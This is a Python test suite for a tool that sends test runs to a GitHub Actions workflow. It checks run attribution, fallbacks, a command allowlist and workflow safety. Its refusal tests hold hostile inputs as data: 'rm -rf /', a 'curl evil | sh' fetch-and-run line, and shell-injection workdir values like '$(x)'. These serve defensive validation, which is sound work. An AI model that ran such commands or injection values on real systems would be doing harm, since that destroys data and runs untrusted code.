"""remote_test: a heavy test run goes to GitHub by construction, with loud reasoned fallbacks.

Real git (a bare origin + a clone in tmp dirs); `gh` is a REAL recorder script on PATH (no monkeypatching of our code).
"""
from __future__ import annotations

import fcntl
import hashlib
import io
import json
import os
import re
import stat
import subprocess
import sys
import textwrap
from pathlib import Path

import pytest
import yaml

from tools.noctus.dev import ci_verdict as cv
from tools.noctus.dev import hw_admission as hw
from tools.noctus.dev import remote_test as rt

REPO = Path(__file__).resolve().parents[3]
WORKFLOW = REPO / ".github/workflows/remote-test.yml"
ACTION = REPO / ".github/actions/python-test-env/action.yml"
REPO_NAME = "acme/noc"

GH = textwrap.dedent('''\
    #!__PY__
    import json, os, sys
    st = os.environ["GH_STATE"]
    S = json.load(open(st))
    a = sys.argv[1:]
    S.setdefault("calls", []).append(a)
    def save(): json.dump(S, open(st, "w"))
    if a[:1] == ["api"]:
        path = a[1]
        if path.endswith("/actions/workflows/remote-test.yml"):
            save()
            if S.get("workflow_exists", True):
                print("{}"); sys.exit(0)
            print("gh: Not Found (HTTP 404)", file=sys.stderr); sys.exit(1)
        if "/workflows/remote-test.yml/runs" in path:  # GitHub lists newest first
            save(); print(json.dumps({"workflow_runs": list(reversed(S.get("runs", [])))})); sys.exit(0)
        if "/actions/runs/" in path:
            rid = path.rsplit("/", 1)[1]
            run = [r for r in S.get("runs", []) if str(r["id"]) == rid][0]
            run = {**run, "status": "completed", "conclusion": S.get("conclusion", "success"),
                   "head_sha": S.get("final_head_sha", run["head_sha"])}
            save(); print(json.dumps(run)); sys.exit(0)
    if a[:2] == ["workflow", "run"]:
        inputs = {x.split("=", 1)[0]: x.split("=", 1)[1] for i, x in enumerate(a) if i and a[i - 1] == "-f"}
        if S.get("reject_inputs"):  # a ref whose remote-test.yml predates an input
            save(); print("could not create workflow dispatch event: HTTP 422: Unexpected inputs provided: "
                          + json.dumps(S["reject_inputs"]), file=sys.stderr); sys.exit(1)
        S.setdefault("dispatches", []).append({"workflow": a[2], "ref": a[a.index("--ref") + 1], "inputs": inputs})
        def add(rid, nonce):  # the run-name GitHub renders from the ref's remote-test.yml
            title = "Remote test" if S.get("no_run_name") else f"Remote test [{nonce}] {inputs.get('workdir')}: {inputs.get('cmd')}"
            S.setdefault("runs", []).append({"id": rid, "head_sha": S["tip"], "event": "workflow_dispatch",
                                              "display_title": title,
                                              "html_url": f"https://github.com/acme/noc/actions/runs/{rid}"})
        add(5001 + 10 * (len(S["dispatches"]) - 1), inputs.get("nonce", ""))
        if S.get("concurrent_sibling"):  # another session dispatched on the same branch+sha ~1s later
            add(5002, "rt-someoneelse0000")
        save(); sys.exit(0)
    if a[:2] == ["run", "watch"]:
        save(); print(f"Run Remote test ({a[2]}) completed"); sys.exit(0)
    if a[:2] == ["run", "view"]:
        save(); sys.stdout.write(S.get("logs", {}).get(a[2], S.get("log", ""))); sys.exit(0)
    save(); print("recorder: unhandled " + " ".join(a), file=sys.stderr); sys.exit(2)
''')


def _git(cwd, *args):
    env = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@t"}
    return subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True, env=env).stdout.strip()


def _log(code, step="Run test command"):
    lines = ["collected 2 items", "FAILED tests/test_a.py::test_x - assert 1 == 2" if code else "2 passed in 0.1s",
             f"{rt.MARKER}{code}"]
    return "\n".join(f"Remote test\t{step}\t2026-11-16T10:00:0{i}Z {ln}" for i, ln in enumerate(lines))


class World:
    def __init__(self, work, head, state, client):
        self.dir, self.head, self.state, self.client = work, head, state, client
        self.rows: list[dict] = []
        self.err = io.StringIO()

    def set(self, **kw):
        self.state.write_text(json.dumps({**json.loads(self.state.read_text()), **kw}))

    def st(self):
        return json.loads(self.state.read_text())

    def run(self, argv=None, mode=None):
        argv = argv or ["bash", "-c", "cd sub && pytest t.py -q"]
        return rt.try_remote("pytest:sub", argv, cwd=str(self.dir), mode=mode, client=self.client, log=self.rows.append,
                             err=self.err, sleep=lambda _s: None)


@pytest.fixture()
def world(tmp_path, monkeypatch):
    bare = tmp_path / "origin.git"
    _git(tmp_path, "init", "-q", "--bare", "-b", "feat/x", str(bare))
    work = tmp_path / "work"
    _git(tmp_path, "clone", "-q", str(bare), str(work))
    _git(work, "checkout", "-q", "-b", "feat/x")
    (work / "sub").mkdir()
    (work / "sub" / "t.py").write_text("def test_a():\n    assert True\n")
    _git(work, "add", "-A")
    _git(work, "commit", "-q", "-m", "init")
    _git(work, "push", "-q", "origin", "feat/x")
    head = _git(work, "rev-parse", "HEAD")
    binp = tmp_path / "bin"
    binp.mkdir()
    gh = binp / "gh"
    gh.write_text(GH.replace("__PY__", sys.executable))
    gh.chmod(gh.stat().st_mode | stat.S_IEXEC)
    state = tmp_path / "gh-state.json"
    state.write_text(json.dumps({"tip": head, "log": _log(0)}))
    monkeypatch.setenv("GH_STATE", str(state))
    monkeypatch.setenv("PATH", f"{binp}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.delenv("NOCTUS_HW_SLOT_HELD", raising=False)
    monkeypatch.delenv(rt.ENV_BACKEND, raising=False)
    return World(work, head, state, cv.RealGithubClient(str(work), repo=REPO_NAME))


class TestRemoteRun:
    def test_pushed_clean_head_dispatches_exactly_the_command_and_returns_its_exit_code(self, world, capsys):
        world.set(log=_log(3))
        assert world.run() == 3
        (d,) = world.st()["dispatches"]
        nonce = d["inputs"].pop("nonce")
        assert d["inputs"].pop("key") == hashlib.sha1(b"pytest t.py -q").hexdigest()[:16]
        assert d == {"workflow": "remote-test.yml", "ref": "feat/x",
                     "inputs": {"ref": "feat/x", "sha": world.head, "workdir": "sub", "cmd": "pytest t.py -q"}}
        assert re.fullmatch(r"rt-[0-9a-f]{16}", nonce) and world.rows[-1]["nonce"] == nonce
        assert "FAILED tests/test_a.py::test_x" in capsys.readouterr().out
        err = world.err.getvalue()
        assert "REMOTE-TEST START" in err and "actions/runs/5001" in err and "REMOTE-TEST ... Run Remote test" in err
        row = world.rows[-1]
        assert (row["event"], row["backend"], row["run_id"], row["sha"], row["outcome"]["exit_code"]) == \
               ("remote_run", "remote", "5001", world.head, 3) and row["wall_s"] >= 0

    def test_green_is_exit_zero_and_repo_root_workdir_is_dot(self, world):
        assert world.run(["python", "-m", "pytest", "sub/t.py"]) == 0
        inputs = world.st()["dispatches"][0]["inputs"]
        assert inputs["workdir"] == "." and inputs["cmd"] == "python -m pytest sub/t.py"

    def test_absolute_path_under_the_worktree_is_made_relative_to_the_workdir(self, world):
        assert world.run(["bash", "-c", f"cd sub && pytest {world.dir}/sub/t.py"]) == 0
        assert world.st()["dispatches"][0]["inputs"]["cmd"] == "pytest t.py"

    def test_run_judged_at_another_sha_is_unmeasured_never_green(self, world):
        world.set(final_head_sha="f" * 40)
        assert world.run() == rt.EX_TEMPFAIL
        assert "judged ffffffff" in world.err.getvalue() and world.rows[-1]["outcome"]["conclusion"] == "sha_mismatch"

    def test_no_exit_marker_is_unmeasured(self, world):
        world.set(log=_log(0, step="Install dependencies"), conclusion="failure")
        assert world.run() == rt.EX_TEMPFAIL
        assert "UNMEASURED" in world.err.getvalue()


class TestRunAttribution:
    """2026-12-11/12: two `hw_admission run` calls ~1s apart on one branch+sha both reported the SAME run (the newest
    for the sha), so one suite's verdict was another suite's. A client judges ONLY the run carrying its own nonce."""

    def test_concurrent_dispatch_on_the_same_sha_reports_its_own_run_not_the_newest(self, world):
        world.set(concurrent_sibling=True, logs={"5001": _log(3), "5002": _log(0)})
        assert world.run() == 3  # its own red, never the sibling's green
        assert world.rows[-1]["run_id"] == "5001" and "actions/runs/5001" in world.err.getvalue()

    def test_two_dispatches_get_distinct_nonces(self, world):
        world.run()
        world.run(["python", "-m", "pytest", "sub/t.py"])
        a, b = (d["inputs"]["nonce"] for d in world.st()["dispatches"])
        assert a != b

    def test_a_run_without_the_nonce_is_unmeasured_never_borrowed(self, world):
        world.set(no_run_name=True, concurrent_sibling=True, logs={"5001": _log(0), "5002": _log(0)})
        assert world.run() == rt.EX_TEMPFAIL
        assert "UNMEASURED" in world.err.getvalue() and world.rows[-1]["outcome"]["conclusion"] == "unidentified"
        assert not any(c[:2] == ["run", "watch"] for c in world.st()["calls"])

    def test_unidentified_is_unmeasured_even_in_auto_mode(self, world):
        world.set(no_run_name=True)
        assert world.run(mode="auto") == rt.EX_TEMPFAIL

    def test_ref_whose_workflow_predates_the_nonce_falls_back_naming_the_fix(self, world):
        world.set(reject_inputs=["nonce"])
        assert world.run() is None
        assert "predates the nonce input" in world.err.getvalue()


class TestBranchResolution:
    """A harness worktree's local branch (worktree-agent-xxxx) is pushed under another name (feat/<slug>)."""

    def test_configured_upstream_names_the_remote_branch(self, world):
        _git(world.dir, "branch", "-m", "worktree-agent-abc")
        _git(world.dir, "branch", "-u", "origin/feat/x")
        assert world.run() == 0
        (d,) = world.st()["dispatches"]
        assert d["ref"] == "feat/x" and d["inputs"]["ref"] == "feat/x" and world.rows[-1]["branch"] == "feat/x"

    def test_no_upstream_finds_the_remote_branch_whose_tip_is_head(self, world):
        _git(world.dir, "branch", "-m", "worktree-agent-abc")
        _git(world.dir, "branch", "--unset-upstream")
        assert world.run() == 0
        assert world.st()["dispatches"][0]["ref"] == "feat/x"

    def test_upstream_behind_head_still_declines_as_unpushed(self, world):
        _git(world.dir, "branch", "-m", "worktree-agent-abc")
        _git(world.dir, "branch", "-u", "origin/feat/x")
        (world.dir / "sub" / "t.py").write_text("def test_a():\n    assert 1\n")
        _git(world.dir, "commit", "-qam", "more")
        assert world.run() is None
        assert "HEAD not pushed" in world.err.getvalue() and "dispatches" not in world.st()


class TestLoudFallbacks:
    def _declined(self, world, part, argv=None):
        assert world.run(argv) is None
        assert "REMOTE-TEST FALLBACK: " in world.err.getvalue() and part in world.err.getvalue()
        assert world.rows[-1]["event"] == "remote_fallback" and part in world.rows[-1]["reason"]
        assert "dispatches" not in world.st()

    def test_unpushed_head(self, world):
        (world.dir / "sub" / "t.py").write_text("def test_a():\n    assert 1\n")
        _git(world.dir, "commit", "-qam", "more")
        self._declined(world, "HEAD not pushed")

    def test_uncommitted_changes(self, world):
        (world.dir / "sub" / "t.py").write_text("def test_a():\n    assert 2\n")
        self._declined(world, "uncommitted changes")

    def test_workflow_missing_on_github(self, world):
        world.set(workflow_exists=False)
        self._declined(world, "remote-test.yml is missing on GitHub")

    def test_gh_not_installed(self, world, monkeypatch):
        import shutil
        git_dir = str(Path(shutil.which("git")).parent)  # PATH that still finds git but not the recorder
        monkeypatch.setenv("PATH", git_dir)
        if shutil.which("gh"):
            pytest.skip("a real gh shares the directory with git")
        self._declined(world, "GitHub unavailable")

    def test_env_assignment_compound_and_detached(self, world):
        self._declined(world, "env assignment", ["bash", "-c", "FOO=1 pytest sub/t.py"])
        self._declined(world, "compound command", ["bash", "-c", "pytest sub/t.py && echo done"])
        _git(world.dir, "checkout", "-q", "--detach")
        self._declined(world, "detached HEAD")

    def test_disallowed_runner_is_declined_loudly(self, world):
        self._declined(world, "not an allowed test runner", ["bash", "-c", "uv run pytest sub/t.py"])

    def test_inherited_slot_stays_local(self, world, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_SLOT_HELD", "/outer")
        self._declined(world, "already holds a local slot")

    def test_build_is_local_by_design_and_silent(self, world):
        assert world.run(["bash", "-c", "cd sub && vite build"]) is None
        assert world.err.getvalue() == "" and world.rows == []

    def test_local_flag_and_env(self, world, monkeypatch):
        assert world.run(mode="local") is None and "local backend requested" in world.err.getvalue()
        monkeypatch.setenv(rt.ENV_BACKEND, "local")
        assert world.run() is None and "dispatches" not in world.st()

    def test_remote_mode_never_falls_back(self, world):
        world.set(workflow_exists=False)
        assert world.run(mode="remote") == rt.EX_TEMPFAIL
        assert "forbids a local fallback" in world.err.getvalue() and world.rows[-1]["backend"] == "refused"


class TestAllowlist:
    @pytest.mark.parametrize("argv", [["pytest", "-q"], ["python", "-m", "pytest", "x"], ["vitest", "run"],
                                      ["npx", "vitest", "run"], ["npm", "test"],
                                      ["npm", "run", "test", "--", "-t", "a b"]])
    def test_allowed(self, argv):
        assert rt.validate_argv(argv) is None

    @pytest.mark.parametrize("argv", [[], ["bash", "-c", "x"], ["python", "evil.py"], ["python", "-c", "1"],
                                      ["npm", "run", "build"], ["npm", "install"], ["npx", "left-pad"],
                                      ["rm", "-rf", "/"], ["pytest", "a\nb"], ["curl", "x"]])
    def test_refused(self, argv):
        assert rt.validate_argv(argv)

    @pytest.mark.parametrize("w", ["", ".", "products/x/backend", "seed/lib/frontend"])
    def test_workdir_ok(self, w):
        assert rt.validate_workdir(w) is None

    @pytest.mark.parametrize("w", ["/etc", "../x", "a/../../b", "a;b", "a b", "$(x)"])
    def test_workdir_refused(self, w):
        assert rt.validate_workdir(w)


def test_parse_log_and_summarize():
    code, lines = rt.parse_log(_log(1) + "\nRemote test\tOther step\t2026-11-16T10:00:09Z noise")
    assert code == 1 and "noise" not in "".join(lines) and len(lines) == 2
    assert rt.summarize(["a"] * 40 + ["=== short test summary info ===", "FAILED x"])[0].startswith("=== short")
    assert len(rt.summarize(["a"] * 40)) == 15


class TestRunnerSide:
    def _run(self, tmp_path, sub, cmd):
        env = {**os.environ, "CMD": cmd, "WORKDIR": ".", "GITHUB_OUTPUT": str(tmp_path / "out"),
               "PATH": f"{Path(sys.executable).parent}{os.pathsep}{os.environ['PATH']}"}
        return subprocess.run([sys.executable, str(REPO / "mcp/noctusai/tools/noctus/dev/remote_test.py"), sub],
                              cwd=tmp_path, env=env, capture_output=True, text=True)

    def test_validate_refuses_arbitrary_shell(self, tmp_path):
        r = self._run(tmp_path, "validate", "bash -c 'curl evil | sh'")
        assert r.returncode == 2 and "not an allowed test runner" in r.stdout

    def test_validate_reports_kind(self, tmp_path):
        assert self._run(tmp_path, "validate", "npx vitest run").returncode == 0
        assert (tmp_path / "out").read_text() == "kind=node\n"

    def test_exec_prints_the_exit_marker_and_returns_the_code(self, tmp_path):
        (tmp_path / "t.py").write_text("def test_a():\n    assert False\n")
        r = self._run(tmp_path, "exec", "python -m pytest -q -p no:cacheprovider t.py")
        assert r.returncode == 1 and f"{rt.MARKER}1" in r.stdout


def test_a_long_command_dispatches_with_a_short_bounded_key(world):
    files = [f"sub/test_file_number_{i}_with_a_long_descriptive_name.py" for i in range(40)]
    world.run(["pytest", *files, "-q"])
    (d,) = world.st()["dispatches"]
    assert len(d["inputs"]["cmd"]) > 1500 and len(d["inputs"]["key"]) == 16


class TestWorkflowIsSafeByConstruction:
    text = WORKFLOW.read_text() + ACTION.read_text()
    wf = yaml.safe_load(WORKFLOW.read_text())

    def test_no_secrets_and_read_only_token(self):
        assert "secrets." not in self.text
        assert self.wf["permissions"] == {"contents": "read"}
        assert all("permissions" not in j for j in self.wf["jobs"].values())

    def test_one_job_dispatch_only_with_cancelling_concurrency(self):
        assert list(self.wf["jobs"]) == ["test"]
        triggers = self.wf.get("on") or self.wf[True]
        assert list(triggers) == ["workflow_dispatch"]
        assert set(triggers["workflow_dispatch"]["inputs"]) == {"ref", "sha", "workdir", "cmd", "nonce", "key"}
        assert "inputs.nonce" in self.wf["run-name"]  # the client matches its own run by this title
        assert self.wf["concurrency"]["cancel-in-progress"] is True
        group = self.wf["concurrency"]["group"]
        assert "inputs.ref" in group and "inputs.key" in group and "inputs.workdir" in group
        assert "inputs.cmd" not in group  # a long command in the group made the file invalid (6-file pytest, 2026-12-12)

    def test_inputs_never_interpolated_into_a_shell_script(self):
        for step in self.wf["jobs"]["test"]["steps"]:
            assert "inputs." not in step.get("run", ""), step.get("name")

    def test_sha_is_checked_and_commands_go_through_the_allowlist(self):
        steps = self.wf["jobs"]["test"]["steps"]
        names = [s.get("name", "") for s in steps]
        assert (names.index("Refuse a sha that is not the ref's head") < names.index("Validate the command (allowlist)")
                < names.index(rt.STEP_NAME))
        runs = " ".join(s.get("run", "") for s in steps)
        assert "remote_test.py validate" in runs and "remote_test.py exec" in runs


class TestSlotSweep:
    @pytest.fixture()
    def slots(self, tmp_path, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_SLOT_DIR", str(tmp_path / "slots"))
        d = tmp_path / "slots"
        d.mkdir()
        return d

    def test_unheld_lock_files_at_or_beyond_max_heavy_are_removed(self, slots):
        for i in range(4):
            (slots / f"slot-{i}.lock").write_text("{}")
        out = hw.sweep_excess_slots(2)
        assert sorted(out["swept"]) == ["slot-2.lock", "slot-3.lock"] and out["held_beyond_max"] == []
        assert sorted(p.name for p in slots.glob("slot-*.lock")) == ["slot-0.lock", "slot-1.lock"]

    def test_a_live_holder_beyond_max_is_reported_never_removed(self, slots):
        f = slots / "slot-2.lock"
        with f.open("a+") as fh:
            fcntl.flock(fh, fcntl.LOCK_EX | fcntl.LOCK_NB)
            out = hw.sweep_excess_slots(2)
        assert out == {"swept": [], "held_beyond_max": ["slot-2.lock"]} and f.exists()

    def test_taking_a_slot_sweeps(self, slots):
        (slots / "slot-5.lock").write_text("{}")
        got = hw._try_slot(1, "j")
        assert got is not None and not (slots / "slot-5.lock").exists()
        got[0].close()


class TestTelemetry:
    def test_report_counts_remote_vs_local_and_fallback_reasons(self, tmp_path, monkeypatch):
        monkeypatch.setenv("NOCTUS_HW_LOG", str(tmp_path / "log.ndjson"))
        hw._log({"event": "remote_run", "backend": "remote", "job": "pytest:x", "wall_s": 40.0, "outcome": {"exit_code": 0}})
        hw._log({"event": "remote_run", "backend": "remote", "job": "pytest:x", "wall_s": 20.0, "outcome": {"exit_code": 1}})
        hw._log({"event": "remote_fallback", "backend": "local", "job": "pytest:x", "reason": "HEAD not pushed"})
        b = hw.report()["backends"]
        assert (b["remote_runs"], b["remote_wall_s"], b["remote_failed"]) == (2, 60.0, 1)
        assert b["fallbacks"] == {"HEAD not pushed": 1} and b["local_runs"] == 0
